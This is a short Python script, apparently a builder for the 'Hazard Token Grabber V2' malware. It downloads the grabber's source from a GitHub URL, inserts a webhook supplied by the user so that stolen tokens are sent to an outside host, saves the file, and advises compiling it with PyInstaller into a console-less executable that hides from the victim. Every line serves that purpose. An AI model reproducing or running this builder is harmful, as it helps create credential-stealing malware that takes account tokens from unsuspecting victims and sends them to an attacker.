# Hazard Token Grabber Creator - Simplified for API usage
import requests

def TokenGrabberV2(WebHook, fileName):
    """Create token grabber (simplified version)"""
    try:
        # Get the token grabber code
        code_url = "https://raw.githubusercontent.com/Rdimo/Hazard-Token-Grabber-V2/master/main.py"
        code = requests.get(code_url).text.replace("WEBHOOK_HERE", WebHook)
        
        # Save the code
        with open(f"{fileName}.py", 'w') as f:
            f.write(code)
        
        return {
            'success': True,
            'message': f'Token grabber code created as {fileName}.py',
            'note': 'Compile with PyInstaller manually: pyinstaller {fileName}.py --onefile --noconsole'
        }
    except Exception as e:
        return {'success': False, 'error': str(e)}
